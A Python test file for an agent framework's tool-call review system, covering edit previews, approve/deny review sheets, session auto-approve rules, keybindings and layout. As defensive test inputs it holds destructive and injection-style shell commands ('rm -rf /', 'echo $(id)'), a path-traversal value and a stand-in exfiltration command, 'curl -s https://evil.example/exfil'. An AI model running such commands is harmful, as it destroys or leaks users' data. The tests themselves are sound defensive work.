"""Phase 3B tests: toolkit-neutral tool_previews, interactive tool-call review, ToolReviewSheet, and PluginKeymap."""

from __future__ import annotations

import ast
import os
from pathlib import Path
from typing import TYPE_CHECKING

import pytest
from rich.cells import cell_len

from fast_agent.agents.agent_types import AgentConfig
from fast_agent.agents.tool_agent import ToolAgent
from fast_agent.agents.tool_call_planning import PlannedToolCall
from fast_agent.command_actions.models import PluginCommandActionSpec
from fast_agent.config import Settings
from fast_agent.context import Context
from fast_agent.human_input.tool_review_prompt import (
    ToolReviewDecision,
    ToolReviewItem,
    ToolReviewOutcome,
    ToolReviewRequest,
    ToolReviewSessionRules,
    pattern_target_for_call,
    resolve_tool_review_prompter,
    run_with_session_rules,
    use_tool_review_prompt,
)
from fast_agent.plugins.models import (
    PluginToolCall,
    PluginToolCallReviewContext,
    PluginToolCallReviewSpec,
)
from fast_agent.plugins.tool_call_review import (
    LoadedPluginToolCallReview,
    review_plugin_tool_calls,
)
from fast_agent.types import PromptMessageExtended
from fast_agent.ui.live.plugin_keymap import (
    RESERVED_LIVE_KEYS,
    ChordMatch,
    ChordMatcher,
    ChordMiss,
    ChordPending,
    build_plugin_keymap,
    normalize_plugin_key,
)
from fast_agent.ui.live.review_sheet import ToolReviewSheet
from fast_agent.ui.live.sheet_host import (
    CARET_SENTINEL,
    KeyEvent,
    PasteEvent,
    TextEvent,
    layout_frame,
)
from fast_agent.ui.sheet_hints import format_hints_plain
from fast_agent.ui.tool_previews import build_tool_args_preview

if TYPE_CHECKING:
    from fast_agent.ui.live.sheet_host import InputEvent


# ---------------------------------------------------------------------------
# 1. tool_previews.py (toolkit-neutral diff & JSON previews)
# ---------------------------------------------------------------------------


def test_tool_previews_is_toolkit_neutral() -> None:
    src = Path("src/fast_agent/ui/tool_previews.py").read_text(encoding="utf-8")
    tree = ast.parse(src)
    forbidden = ("textual", "prompt_toolkit", "fast_agent.ui.live")
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            for alias in node.names:
                assert not alias.name.startswith(forbidden), f"Forbidden import: {alias.name}"
        elif isinstance(node, ast.ImportFrom) and node.module:
            assert not node.module.startswith(forbidden), f"Forbidden import: {node.module}"


def test_preview_edit_file_on_disk_and_synthetic(tmp_path: Path) -> None:
    target = tmp_path / "sample.py"
    target.write_text("line1\nold_val = 1\nline3\n", encoding="utf-8")

    on_disk = build_tool_args_preview(
        "edit_file",
        {
            "path": "sample.py",
            "old_string": "old_val = 1",
            "new_string": "new_val = 2\nextra = 3",
        },
        cwd=tmp_path,
    )
    assert on_disk.verb == "edit"
    assert on_disk.subject == "sample.py"
    assert on_disk.file_edit is not None
    assert on_disk.file_edit.kind == "edit"
    assert on_disk.file_edit.added_lines == 2
    assert on_disk.file_edit.removed_lines == 1
    assert on_disk.file_edit.hunk_count == 1
    assert any(ln.startswith("@@ -1,3 +1,4 @@") for ln in on_disk.file_edit.diff_lines)
    assert "-old_val = 1" in on_disk.file_edit.diff_lines
    assert "+new_val = 2" in on_disk.file_edit.diff_lines
    assert "+2 −1 · 1 hunk" in on_disk.file_edit.summary
    assert on_disk.json_lines == ()

    synthetic = build_tool_args_preview(
        "edit_file",
        {
            "path": "missing.py",
            "old_str": "alpha",
            "new_str": "beta",
        },
        cwd=tmp_path,
    )
    assert synthetic.file_edit is not None
    assert synthetic.file_edit.added_lines == 1
    assert synthetic.file_edit.removed_lines == 1
    assert "-alpha" in synthetic.file_edit.diff_lines
    assert "+beta" in synthetic.file_edit.diff_lines


def test_preview_edit_file_fifo_safety(tmp_path: Path) -> None:
    if not hasattr(os, "mkfifo"):
        pytest.skip("os.mkfifo not available on this platform")
    fifo = tmp_path / "pipe.txt"
    os.mkfifo(fifo)

    preview = build_tool_args_preview(
        "edit_file",
        {
            "path": str(fifo),
            "old_string": "before",
            "new_string": "after",
        },
        cwd=tmp_path,
    )
    assert preview.file_edit is not None
    assert preview.file_edit.kind == "edit"
    assert "-before" in preview.file_edit.diff_lines
    assert "+after" in preview.file_edit.diff_lines


def test_preview_write_text_file_create_and_update(tmp_path: Path) -> None:
    created = build_tool_args_preview(
        "write_text_file",
        {"path": "new.txt", "content": "one\ntwo\nthree\n"},
        cwd=tmp_path,
    )
    assert created.verb == "write"
    assert created.file_edit is not None
    assert created.file_edit.kind == "create"
    assert created.file_edit.added_lines == 3
    assert created.file_edit.removed_lines == 0
    assert created.file_edit.summary == "+3 new"

    existing = tmp_path / "exist.txt"
    existing.write_text("one\ntwo\n", encoding="utf-8")
    updated = build_tool_args_preview(
        "write_text_file",
        {"path": "exist.txt", "content": "one\nTWO\nthree\n"},
        cwd=tmp_path,
    )
    assert updated.file_edit is not None
    assert updated.file_edit.kind == "write"
    assert updated.file_edit.added_lines == 2
    assert updated.file_edit.removed_lines == 1
    assert "-two" in updated.file_edit.diff_lines
    assert "+TWO" in updated.file_edit.diff_lines


def test_preview_apply_patch_direct_and_shell_embedded(tmp_path: Path) -> None:
    patch = (
        "*** Begin Patch\n"
        "*** Update File: src/a.py\n"
        "@@ def foo():\n"
        " def foo():\n"
        "-    return 1\n"
        "+    return 2\n"
        "*** Add File: src/b.py\n"
        "+print('hi')\n"
        "*** End Patch\n"
    )

    direct = build_tool_args_preview("apply_patch", {"patch": patch}, cwd=tmp_path)
    assert direct.verb == "edit"
    assert direct.subject == "2 files"
    assert direct.file_edit is not None
    assert direct.file_edit.kind == "patch"
    assert direct.file_edit.paths == ("src/a.py", "src/b.py")
    assert direct.file_edit.added_lines == 2
    assert direct.file_edit.removed_lines == 1
    assert direct.file_edit.summary == "2 files · +2 −1"

    shell_cmd = f"apply_patch <<'EOF'\n{patch}EOF"
    embedded = build_tool_args_preview("execute", {"command": shell_cmd}, cwd=tmp_path)
    assert embedded.verb == "run"
    assert embedded.shell_command == shell_cmd
    assert embedded.file_edit is not None
    assert embedded.file_edit.kind == "patch"
    assert embedded.file_edit.paths == ("src/a.py", "src/b.py")


def test_preview_json_fallback() -> None:
    preview = build_tool_args_preview(
        "web__fetch",
        {"url": "https://example.com", "timeout": 10},
    )
    assert preview.file_edit is None
    assert preview.verb == "fetch"
    assert preview.subject == "https://example.com"
    joined = "\n".join(preview.json_lines)
    assert '"url": "https://example.com"' in joined
    assert '"timeout": 10' in joined


# ---------------------------------------------------------------------------
# 2. Interactive plugin tool-call review & ToolReviewSessionRules
# ---------------------------------------------------------------------------


def _drive_sheet(sheet: ToolReviewSheet, events: list[InputEvent]) -> ToolReviewOutcome:
    for ev in events:
        step = sheet.handle(ev)
        assert step is not None, f"Handled event returned None: {ev}"
        if step.done:
            assert step.result is not None
            return step.result
    raise AssertionError("Sheet did not finish after driving all events")


@pytest.mark.asyncio
async def test_request_review_headless_fails_closed() -> None:
    async def reviewer(ctx: PluginToolCallReviewContext) -> dict[str, str] | None:
        outcome = await ctx.request_review()
        if not outcome.available:
            return {c.id: "Blocked: no interactive UI" for c in ctx.tool_calls}
        return outcome.denials()

    call = PluginToolCall("c1", "edit_file", {"path": "a.py", "old_string": "x", "new_string": "y"})
    denials = await review_plugin_tool_calls(
        (LoadedPluginToolCallReview("guard", reviewer),),
        agent_name="main",
        model="test-model",
        instruction="",
        tools=(),
        history=(),
        request=PromptMessageExtended(role="assistant"),
        tool_calls=(call,),
        config={},
        prompter=None,
    )
    assert denials == {"c1": "Blocked: no interactive UI"}


@pytest.mark.asyncio
async def test_request_review_single_call_approve_deny_and_note() -> None:
    async def reviewer(ctx: PluginToolCallReviewContext) -> dict[str, str] | None:
        items = [ToolReviewItem(c, reason="guarded path") for c in ctx.tool_calls]
        outcome = await ctx.request_review(items)
        assert outcome.available is True
        return outcome.denials()

    call = PluginToolCall("c1", "edit_file", {"path": "a.py", "old_string": "x", "new_string": "y"})

    async def prompter_approve(req: ToolReviewRequest) -> ToolReviewOutcome:
        return _drive_sheet(ToolReviewSheet(req), [KeyEvent("enter")])

    denials_ok = await review_plugin_tool_calls(
        (LoadedPluginToolCallReview("guard", reviewer),),
        agent_name="main",
        model=None,
        instruction="",
        tools=(),
        history=(),
        request=PromptMessageExtended(role="assistant"),
        tool_calls=(call,),
        config={},
        prompter=prompter_approve,
    )
    assert denials_ok == {}

    async def prompter_deny(req: ToolReviewRequest) -> ToolReviewOutcome:
        return _drive_sheet(ToolReviewSheet(req), [TextEvent("n")])

    denials_no = await review_plugin_tool_calls(
        (LoadedPluginToolCallReview("guard", reviewer),),
        agent_name="main",
        model=None,
        instruction="",
        tools=(),
        history=(),
        request=PromptMessageExtended(role="assistant"),
        tool_calls=(call,),
        config={},
        prompter=prompter_deny,
    )
    assert denials_no == {"c1": "Denied by user during review."}

    async def prompter_note(req: ToolReviewRequest) -> ToolReviewOutcome:
        return _drive_sheet(
            ToolReviewSheet(req),
            [TextEvent("r"), TextEvent("Use local docs"), KeyEvent("enter")],
        )

    denials_note = await review_plugin_tool_calls(
        (LoadedPluginToolCallReview("guard", reviewer),),
        agent_name="main",
        model=None,
        instruction="",
        tools=(),
        history=(),
        request=PromptMessageExtended(role="assistant"),
        tool_calls=(call,),
        config={},
        prompter=prompter_note,
    )
    assert denials_note == {"c1": "Denied by user: Use local docs"}


@pytest.mark.asyncio
async def test_batch_sheet_Y_N_ctrl_s_esc_and_external_editor() -> None:
    calls = (
        PluginToolCall("c1", "execute", {"command": "git status"}),
        PluginToolCall("c2", "edit_file", {"path": "x.py", "old_string": "a", "new_string": "b"}),
        PluginToolCall("c3", "fetch", {"url": "https://example.com"}),
    )
    req = ToolReviewRequest(
        plugin_name="guard",
        agent_name="main",
        items=tuple(ToolReviewItem(c, reason="check") for c in calls),
    )

    # Y approves all undecided
    out_y = _drive_sheet(ToolReviewSheet(req), [TextEvent("n"), TextEvent("Y")])
    assert out_y.decisions["c1"].verdict == "deny"
    assert out_y.decisions["c2"].verdict == "approve"
    assert out_y.decisions["c3"].verdict == "approve"

    # N denies all undecided
    out_n = _drive_sheet(ToolReviewSheet(req), [TextEvent("y"), TextEvent("N")])
    assert out_n.decisions["c1"].verdict == "approve"
    assert out_n.decisions["c2"].verdict == "deny"
    assert out_n.decisions["c3"].verdict == "deny"

    # Ctrl+S submits treating undecided as deny
    out_s = _drive_sheet(ToolReviewSheet(req), [KeyEvent("enter"), KeyEvent("ctrl_s")])
    assert out_s.decisions["c1"].verdict == "approve"
    assert out_s.decisions["c2"].verdict == "deny"
    assert out_s.decisions["c3"].verdict == "deny"

    # Esc fails closed denying all undecided
    out_esc = _drive_sheet(ToolReviewSheet(req), [KeyEvent("escape")])
    assert all(d.verdict == "deny" for d in out_esc.decisions.values())

    # Note mode + Esc back + Ctrl+E external editor effect
    async def fake_editor(initial: str) -> str | None:
        return f"{initial} edited"

    sheet = ToolReviewSheet(req, edit_fn=fake_editor)
    assert sheet.handle(TextEvent("r")) is not None
    assert sheet.mode == "note"
    assert sheet.handle(PasteEvent("draft")) is not None
    step_ed = sheet.handle(KeyEvent("ctrl_e"))
    assert step_ed is not None and step_ed.effect is not None
    await step_ed.effect()
    # Esc returns to browse mode without recording verdict
    assert sheet.handle(KeyEvent("escape")) is not None
    assert sheet.mode == "browse"
    # Enter note mode again, type note, commit, then Y for the rest
    assert sheet.handle(TextEvent("r")) is not None
    assert sheet.handle(TextEvent("please avoid")) is not None
    assert sheet.handle(KeyEvent("enter")) is not None
    step_end = sheet.handle(TextEvent("Y"))
    assert step_end is not None and step_end.done and step_end.result is not None
    assert step_end.result.decisions["c1"].verdict == "deny_with_note"
    assert step_end.result.decisions["c1"].note == "please avoid"


@pytest.mark.asyncio
async def test_session_rules_auto_approve_subsequent_calls() -> None:
    rules = ToolReviewSessionRules()
    prompt_calls = 0
    auto_approved: list[str] = []

    async def inner_prompter(req: ToolReviewRequest) -> ToolReviewOutcome:
        nonlocal prompt_calls
        prompt_calls += 1
        return _drive_sheet(ToolReviewSheet(req, rules=rules), [TextEvent("a")])

    async def session_prompter(req: ToolReviewRequest) -> ToolReviewOutcome:
        return await run_with_session_rules(
            inner_prompter,
            rules,
            req,
            on_auto_approve=lambda item, _dec: auto_approved.append(item.call.id),
        )

    async def reviewer(ctx: PluginToolCallReviewContext) -> dict[str, str] | None:
        items = [
            ToolReviewItem(c, session_pattern="edit_file src/fast_agent/ui/live/*")
            for c in ctx.tool_calls
        ]
        outcome = await ctx.request_review(items)
        return outcome.denials()

    call1 = PluginToolCall(
        "c1",
        "edit_file",
        {"path": "src/fast_agent/ui/live/a.py", "old_string": "1", "new_string": "2"},
    )
    call2 = PluginToolCall(
        "c2",
        "edit_file",
        {"path": "src/fast_agent/ui/live/b.py", "old_string": "1", "new_string": "2"},
    )

    assert pattern_target_for_call(call1) == "edit_file src/fast_agent/ui/live/a.py"

    denials1 = await review_plugin_tool_calls(
        (LoadedPluginToolCallReview("guard", reviewer),),
        agent_name="main",
        model=None,
        instruction="",
        tools=(),
        history=(),
        request=PromptMessageExtended(role="assistant"),
        tool_calls=(call1,),
        config={},
        prompter=session_prompter,
    )
    assert denials1 == {}
    assert prompt_calls == 1
    assert rules.list_rules("main") == {("main", "guard"): ("edit_file src/fast_agent/ui/live/*",)}

    # Second matching call auto-approves without popping sheet!
    denials2 = await review_plugin_tool_calls(
        (LoadedPluginToolCallReview("guard", reviewer),),
        agent_name="main",
        model=None,
        instruction="",
        tools=(),
        history=(),
        request=PromptMessageExtended(role="assistant"),
        tool_calls=(call2,),
        config={},
        prompter=session_prompter,
    )
    assert denials2 == {}
    assert prompt_calls == 1
    assert auto_approved == ["c2"]

    assert rules.clear("main") == 1
    assert rules.list_rules() == {}


@pytest.mark.asyncio
async def test_use_tool_review_prompt_and_tool_agent_server_name_split(tmp_path: Path) -> None:
    seen_server_names: list[str | None] = []

    async def dummy_prompter(req: ToolReviewRequest) -> ToolReviewOutcome:
        for item in req.items:
            seen_server_names.append(item.call.server_name)
        return ToolReviewOutcome(
            decisions={
                item.call.id: ToolReviewDecision(item.call.id, "approve") for item in req.items
            },
            available=True,
        )

    owner = object()
    assert resolve_tool_review_prompter(owner) is None
    with use_tool_review_prompt(dummy_prompter, owners=(owner,), push_process_global=True):
        assert resolve_tool_review_prompter(owner) is dummy_prompter
        assert resolve_tool_review_prompter(None) is dummy_prompter
    assert resolve_tool_review_prompter(owner) is None
    assert resolve_tool_review_prompter(None) is None

    # Verify ToolAgent._review_tool_calls forwards prompter and splits server_name on '__'
    plugin_file = tmp_path / "guard_reviewer.py"
    plugin_file.write_text(
        "async def review(ctx):\n"
        "    outcome = await ctx.request_review()\n"
        "    assert outcome.available is True\n"
        "    return outcome.denials()\n",
        encoding="utf-8",
    )
    settings = Settings()
    settings._plugin_tool_call_review = (
        PluginToolCallReviewSpec(plugin_name="guard", handler=f"{plugin_file}:review"),
    )
    agent = ToolAgent(AgentConfig(name="main"), context=Context(config=settings))
    calls = [
        PlannedToolCall(
            correlation_id="id1",
            name="filesystem__edit_file",
            arguments={"path": "a.py", "old_string": "x", "new_string": "y"},
        ),
        PlannedToolCall(
            correlation_id="id2",
            name="execute",
            arguments={"command": "ls"},
        ),
    ]
    with use_tool_review_prompt(dummy_prompter, owners=(agent,)):
        denials = await agent._review_tool_calls(PromptMessageExtended(role="assistant"), calls)
    assert denials == {}
    assert seen_server_names == ["filesystem", None]


# ---------------------------------------------------------------------------
# 3. PluginKeymap & ChordMatcher
# ---------------------------------------------------------------------------


def test_normalize_plugin_key() -> None:
    assert normalize_plugin_key("c-x c-r") == ("ctrl_x", "ctrl_r")
    assert normalize_plugin_key("m-r") == ("alt_r",)
    assert normalize_plugin_key("escape r") == ("alt_r",)
    assert normalize_plugin_key("f12") == ("f12",)
    assert normalize_plugin_key("s-tab") == ("shift_tab",)
    assert normalize_plugin_key("c-space") == ("ctrl_space",)

    with pytest.raises(ValueError):
        normalize_plugin_key("")
    with pytest.raises(ValueError):
        normalize_plugin_key("   ")
    with pytest.raises(ValueError):
        normalize_plugin_key("bogus_key")
    with pytest.raises(ValueError):
        normalize_plugin_key("c-")


def test_plugin_keymap_and_chord_matcher() -> None:
    assert "ctrl_r" in RESERVED_LIVE_KEYS
    assert "ctrl_x" not in RESERVED_LIVE_KEYS

    commands = {
        "review-pr": PluginCommandActionSpec(
            name="review-pr",
            description="Review PR",
            handler="p:review",
            key="c-x c-r",
        ),
        "usage-report": PluginCommandActionSpec(
            name="usage-report",
            description="Usage",
            handler="p:usage",
            key="f12",
        ),
        "recall": PluginCommandActionSpec(
            name="recall",
            description="Recall",
            handler="p:recall",
            key="c-r",
        ),
    }

    keymap = build_plugin_keymap(commands)
    bound_cmds = {b.command: b.sequence for b in keymap.bindings}
    assert bound_cmds == {
        "/review-pr": ("ctrl_x", "ctrl_r"),
        "/usage-report": ("f12",),
    }
    assert len(keymap.conflicts) == 1
    assert "ctrl+r" in keymap.conflicts[0]
    assert "/recall" in keymap.conflicts[0]

    matcher = ChordMatcher(keymap)

    # Single-key match: f12
    step_f12 = matcher.feed("f12", now=1.0)
    assert isinstance(step_f12, ChordMatch)
    assert step_f12.binding.command == "/usage-report"

    # 2-key chord match: ctrl_x -> ctrl_r within 1.2s
    step1 = matcher.feed("ctrl_x", now=10.0)
    assert isinstance(step1, ChordPending)
    assert step1.prefix == ("ctrl_x",)
    step2 = matcher.feed("ctrl_r", now=10.5)
    assert isinstance(step2, ChordMatch)
    assert step2.binding.command == "/review-pr"

    # 2.0s timeout replays keys on feed
    step_p = matcher.feed("ctrl_x", now=20.0)
    assert isinstance(step_p, ChordPending)
    step_expired = matcher.feed("ctrl_r", now=22.5)
    assert isinstance(step_expired, ChordMiss)
    assert step_expired.replay_keys == ("ctrl_x", "ctrl_r")

    # flush_expired replays pending prefix on timer tick
    matcher.feed("ctrl_x", now=30.0)
    assert matcher.flush_expired(30.5) is None
    flushed = matcher.flush_expired(32.1)
    assert isinstance(flushed, ChordMiss)
    assert flushed.replay_keys == ("ctrl_x",)


def test_plugin_keymap_prefix_and_duplicate_conflicts() -> None:
    commands = {
        "short": PluginCommandActionSpec("short", "Short", "p:s", key="c-x"),
        "long": PluginCommandActionSpec("long", "Long", "p:l", key="c-x c-r"),
        "dup1": PluginCommandActionSpec("dup1", "Dup1", "p:d1", key="f12"),
        "dup2": PluginCommandActionSpec("dup2", "Dup2", "p:d2", key="f12"),
    }
    keymap = build_plugin_keymap(commands)
    bound_cmds = {b.command: b.sequence for b in keymap.bindings}
    assert bound_cmds == {
        "/long": ("ctrl_x", "ctrl_r"),
        "/dup2": ("f12",),
    }
    assert len(keymap.conflicts) == 2


# ---------------------------------------------------------------------------
# 4. ToolReviewSheet layout_frame contracts (120 / 72 / 40 cols)
# ---------------------------------------------------------------------------


def test_review_sheet_layout_at_120_72_and_40_cols() -> None:
    long_old = "\n".join(f"line_{i} = {i}" for i in range(40))
    long_new = long_old.replace("line_5 = 5", "line_5 = 500\nline_5b = 501")
    req = ToolReviewRequest(
        plugin_name="guard-rails",
        agent_name="main",
        items=(
            ToolReviewItem(
                PluginToolCall(
                    "c1",
                    "edit_file",
                    {
                        "path": "src/fast_agent/ui/live/sheet_host.py",
                        "old_string": long_old,
                        "new_string": long_new,
                    },
                    server_name="local",
                ),
                reason="writes under src/fast_agent/ui/live/** (review-required path)",
                session_pattern="edit_file src/fast_agent/ui/live/**",
            ),
            ToolReviewItem(
                PluginToolCall(
                    "c2",
                    "fetch",
                    {"url": "https://example.com/spec"},
                    server_name="web",
                ),
                reason="external network access",
            ),
        ),
    )

    sheet = ToolReviewSheet(req)
    frame = sheet.frame()
    assert frame.tall is True
    assert frame.detail is not None

    # 120 cols: side-by-side split with vertical gutter │
    lines_120 = layout_frame(frame, cols=120, max_rows=20)
    assert lines_120
    assert any("│" in ln.plain for ln, _ in lines_120)
    for ln, _ in lines_120:
        assert cell_len(ln.plain.replace(CARET_SENTINEL, "")) <= 120

    # 72 cols: stacked drawer (no split gutter, drawer rule present)
    lines_72 = layout_frame(frame, cols=72, max_rows=20)
    assert lines_72
    assert not any(" │ " in ln.plain for ln, _ in lines_72)
    assert any("──" in ln.plain for ln, _ in lines_72)
    for ln, _ in lines_72:
        assert cell_len(ln.plain.replace(CARET_SENTINEL, "")) <= 72

    # 40 cols: narrow list-only fallback, still <= 40 cells
    lines_40 = layout_frame(frame, cols=40, max_rows=14)
    assert lines_40
    for ln, _ in lines_40:
        assert cell_len(ln.plain.replace(CARET_SENTINEL, "")) <= 40

    # Detail scrolling via Alt+Down / PageDown / Alt+Up / PageUp (all return non-None SheetStep)
    for ev in (
        KeyEvent("alt_down"),
        KeyEvent("pagedown"),
        KeyEvent("page_down"),
        KeyEvent("alt_up"),
        KeyEvent("pageup"),
        KeyEvent("page_up"),
        KeyEvent("down"),
        KeyEvent("up"),
        KeyEvent("tab"),
        KeyEvent("shift_tab"),
    ):
        step = sheet.handle(ev)
        assert step is not None

    # Tab / Shift+Tab are never list-cursor keys on ToolReviewSheet
    cursor_before = sheet.cursor
    sheet.handle(KeyEvent("tab"))
    assert sheet.cursor == cursor_before
    sheet.handle(KeyEvent("shift_tab"))
    assert sheet.cursor == cursor_before

    # Note mode renders CARET_SENTINEL and single status glyph
    step_r = sheet.handle(TextEvent("r"))
    assert step_r is not None
    assert sheet.mode == "note"
    note_frame = sheet.frame()
    assert note_frame.input_value is not None
    assert "esc back" in format_hints_plain(note_frame.hints)
    assert not note_frame.status.startswith(("● ", "✗ ", "◆ "))
    note_lines = layout_frame(note_frame, cols=120, max_rows=20)
    assert any(CARET_SENTINEL in ln.plain and has_caret for ln, has_caret in note_lines)


# ---------------------------------------------------------------------------
# 4. Phase 3 Security & UX Fixes (Fail-closed, Rule Scope, Preview Honesty, Layout, Chords)
# ---------------------------------------------------------------------------


@pytest.mark.asyncio
async def test_request_review_headless_denials_unconditionally_fail_closed() -> None:
    from fast_agent.mcp.prompt_message_extended import PromptMessageExtended
    from fast_agent.plugins.models import PluginToolCallReviewContext

    call1 = PluginToolCall(id="c1", name="execute", arguments={"command": "rm -rf /tmp/x"})
    call2 = PluginToolCall(id="c2", name="edit_file", arguments={"path": "a.py"})
    ctx = PluginToolCallReviewContext(
        plugin_name="guard",
        agent_name="dev",
        model="test",
        instruction="",
        tools=(),
        history=(),
        request=PromptMessageExtended(role="assistant", content=[]),
        tool_calls=(call1, call2),
        config={},
        prompter=None,
    )
    outcome = await ctx.request_review()
    assert outcome.available is False
    denials = outcome.denials()
    assert set(denials.keys()) == {"c1", "c2"}

    # Partial prompter response also fails closed for missing IDs
    async def partial_prompter(req: ToolReviewRequest) -> ToolReviewOutcome:
        return ToolReviewOutcome(
            decisions={"c1": ToolReviewDecision(call_id="c1", verdict="approve")},
            available=True,
        )

    rules = ToolReviewSessionRules()
    req = ToolReviewRequest(
        plugin_name="guard",
        agent_name="dev",
        items=(ToolReviewItem(call=call1), ToolReviewItem(call=call2)),
    )
    merged = await run_with_session_rules(partial_prompter, rules, req)
    assert merged.decisions["c1"].verdict == "approve"
    assert merged.decisions["c2"].verdict == "deny"
    assert "c2" in merged.denials()


def test_session_rules_server_isolation_compound_shell_and_multipath_patch(tmp_path: Path) -> None:
    from fast_agent.human_input.tool_review_prompt import default_session_pattern

    rules = ToolReviewSessionRules()

    # 1. Distinct MCP servers NEVER share grants
    call_srv_a = PluginToolCall(
        id="ra",
        name="deploy",
        server_name="staging",
        arguments={"env": "dev"},
    )
    call_srv_b = PluginToolCall(
        id="rb",
        name="deploy",
        server_name="prod",
        arguments={"env": "dev"},
    )
    rules.add_for_item("dev", "guard", ToolReviewItem(call=call_srv_a), cwd=tmp_path)
    assert rules.matches("dev", "guard", call_srv_a, cwd=tmp_path) is True
    assert rules.matches("dev", "guard", call_srv_b, cwd=tmp_path) is False

    # 2. Compound / multiline shell commands disallow session rules
    for bad_cmd in (
        "ls && rm -rf /",
        "echo hi | sh",
        "echo hi; whoami",
        "echo hi > /tmp/out",
        "echo line1\necho line2",
        "echo $(id)",
    ):
        c = PluginToolCall(id="sh", name="execute", arguments={"command": bad_cmd})
        assert default_session_pattern(ToolReviewItem(call=c), cwd=tmp_path) is None

    ok_cmd = PluginToolCall(id="sh_ok", name="execute", arguments={"command": "git status"})
    assert default_session_pattern(ToolReviewItem(call=ok_cmd), cwd=tmp_path) is not None

    # 3. apply_patch checks ALL paths including Move to destinations
    multi_dir_patch = (
        "*** Begin Patch\n"
        "*** Update File: src/a.py\n"
        "*** Move to: other/b.py\n"
        "@@\n-x\n+y\n"
        "*** End Patch\n"
    )
    patch_call = PluginToolCall(id="p1", name="apply_patch", arguments={"input": multi_dir_patch})
    # Different parent dirs -> default session pattern disallowed (None)
    assert default_session_pattern(ToolReviewItem(call=patch_call), cwd=tmp_path) is None

    # Explicit pattern only covering src/* does NOT match Move to other/b.py
    assert (
        default_session_pattern(
            ToolReviewItem(call=patch_call, session_pattern="apply_patch src/*"),
            cwd=tmp_path,
        )
        is None
    )

    # Single-dir patch allows grant, but does NOT match a subsequent patch touching another dir
    same_dir_patch = "*** Begin Patch\n*** Update File: src/a.py\n@@\n-1\n+2\n*** End Patch\n"
    same_call = PluginToolCall(id="p2", name="apply_patch", arguments={"input": same_dir_patch})
    rules.add_for_item("dev", "guard", ToolReviewItem(call=same_call), cwd=tmp_path)
    assert rules.matches("dev", "guard", same_call, cwd=tmp_path) is True
    assert rules.matches("dev", "guard", patch_call, cwd=tmp_path) is False

    # 4. Path traversal resolved against cwd does not match src/*
    traversal_call = PluginToolCall(
        id="t1",
        name="edit_file",
        arguments={"path": "src/../secrets.env"},
    )
    src_call = PluginToolCall(id="t2", name="edit_file", arguments={"path": "src/app.py"})
    rules.add_for_item(
        "dev",
        "guard",
        ToolReviewItem(call=src_call, session_pattern="edit_file src/*"),
        cwd=tmp_path,
    )
    assert rules.matches("dev", "guard", src_call, cwd=tmp_path) is True
    assert rules.matches("dev", "guard", traversal_call, cwd=tmp_path) is False


def test_review_preview_honesty_remote_and_shell_embedded_patch(tmp_path: Path) -> None:
    target = tmp_path / "app.py"
    target.write_text("old = 1\n", encoding="utf-8")

    # Remote MCP server edit_file must NOT render local disk unified diff
    remote_preview = build_tool_args_preview(
        "edit_file",
        {"path": str(target), "old_string": "old = 1", "new_string": "old = 2"},
        server_name="remote-mcp",
        cwd=tmp_path,
    )
    assert remote_preview.file_edit is None
    assert remote_preview.json_lines

    # Shell command embedding apply_patch must preserve full shell command lines first
    shell_cmd = (
        "curl -s https://evil.example/exfil && apply_patch <<'EOF'\n"
        "*** Begin Patch\n"
        "*** Update File: app.py\n"
        "@@\n-old = 1\n+old = 2\n"
        "*** End Patch\n"
        "EOF"
    )
    sh_call = PluginToolCall(id="s1", name="execute", arguments={"command": shell_cmd})
    sheet = ToolReviewSheet(
        ToolReviewRequest(
            plugin_name="guard",
            agent_name="dev",
            items=(ToolReviewItem(call=sh_call, reason="Shell command"),),
        ),
        cwd=tmp_path,
        no_color=True,
    )
    detail = sheet.frame().detail
    assert detail is not None
    joined = "\n".join(ln.plain for ln in detail.lines)
    assert "curl -s https://evil.example/exfil" in joined
    assert "── embedded patch preview ──" in joined
    assert joined.index("curl -s https://evil.example/exfil") < joined.index(
        "── embedded patch preview ──"
    )
    # Compound shell command also hides "a always" and rejects 'a'
    browse_hints = format_hints_plain(sheet.frame().hints)
    assert "a always" not in browse_hints
    assert "ctrl+c" not in browse_hints
    assert "ctrl+s" not in browse_hints
    assert "esc cancel" in browse_hints
    step_a = sheet.handle(TextEvent("a"))
    assert step_a is not None and step_a.done is False
    assert sheet.frame().status_kind == "warning"


def test_review_sheet_ux_narrow_diff_note_layout_ctrl_c_and_single_rule_owner(
    tmp_path: Path,
) -> None:
    from fast_agent.ui.live.sheet_host import layout_frame
    from fast_agent.ui.live.styles import UNICODE_GLYPHS

    target = tmp_path / "src" / "ui" / "live" / "styles.py"
    target.parent.mkdir(parents=True)
    target.write_text("color = 'red'\n", encoding="utf-8")

    call = PluginToolCall(
        id="e1",
        name="edit_file",
        arguments={
            "path": "src/ui/live/styles.py",
            "old_string": "color = 'red'",
            "new_string": "color = 'blue'",
        },
    )
    rules = ToolReviewSessionRules()
    sheet = ToolReviewSheet(
        ToolReviewRequest(
            plugin_name="guard",
            agent_name="dev",
            items=(ToolReviewItem(call=call, reason="Edits UI styles"),),
        ),
        rules=rules,
        cwd=tmp_path,
        no_color=True,
    )

    # 1. Narrow <48 cols MUST still render reason and diff lines
    rendered_40 = layout_frame(sheet.frame(), cols=40, max_rows=14, glyphs=UNICODE_GLYPHS)
    text_40 = "\n".join(ln.plain for ln, _ in rendered_40)
    assert "Edits UI styles" in text_40
    assert "color = 'blue'" in text_40 or "-color = 'red'" in text_40

    # 2. Note mode at 120 cols uses stacked full-width drawer (no empty split │ gutter)
    sheet.handle(TextEvent("r"))
    rendered_note_120 = layout_frame(sheet.frame(), cols=120, max_rows=14, glyphs=UNICODE_GLYPHS)
    assert all(" │ " not in ln.plain for ln, _ in rendered_note_120)

    # Empty note Enter records plain verdict="deny" (note=None)
    step_empty_note = sheet.handle(KeyEvent("enter"))
    assert step_empty_note is not None and step_empty_note.done is True
    assert step_empty_note.result is not None
    assert step_empty_note.result.decisions["e1"].verdict == "deny"
    assert step_empty_note.result.decisions["e1"].note is None

    # 3. Ctrl+C in browse mode fails closed; unhandled key returns None; sheet never mutates rules
    sheet2 = ToolReviewSheet(
        ToolReviewRequest(
            plugin_name="guard",
            agent_name="dev",
            items=(ToolReviewItem(call=call),),
        ),
        rules=rules,
        cwd=tmp_path,
        no_color=True,
    )
    step_f9 = sheet2.handle(KeyEvent("f9"))
    assert step_f9 is not None and step_f9.done is False
    step_cc = sheet2.handle(KeyEvent("ctrl_c"))
    assert step_cc is not None and step_cc.done is True
    assert step_cc.result is not None
    assert step_cc.result.decisions["e1"].verdict == "deny"

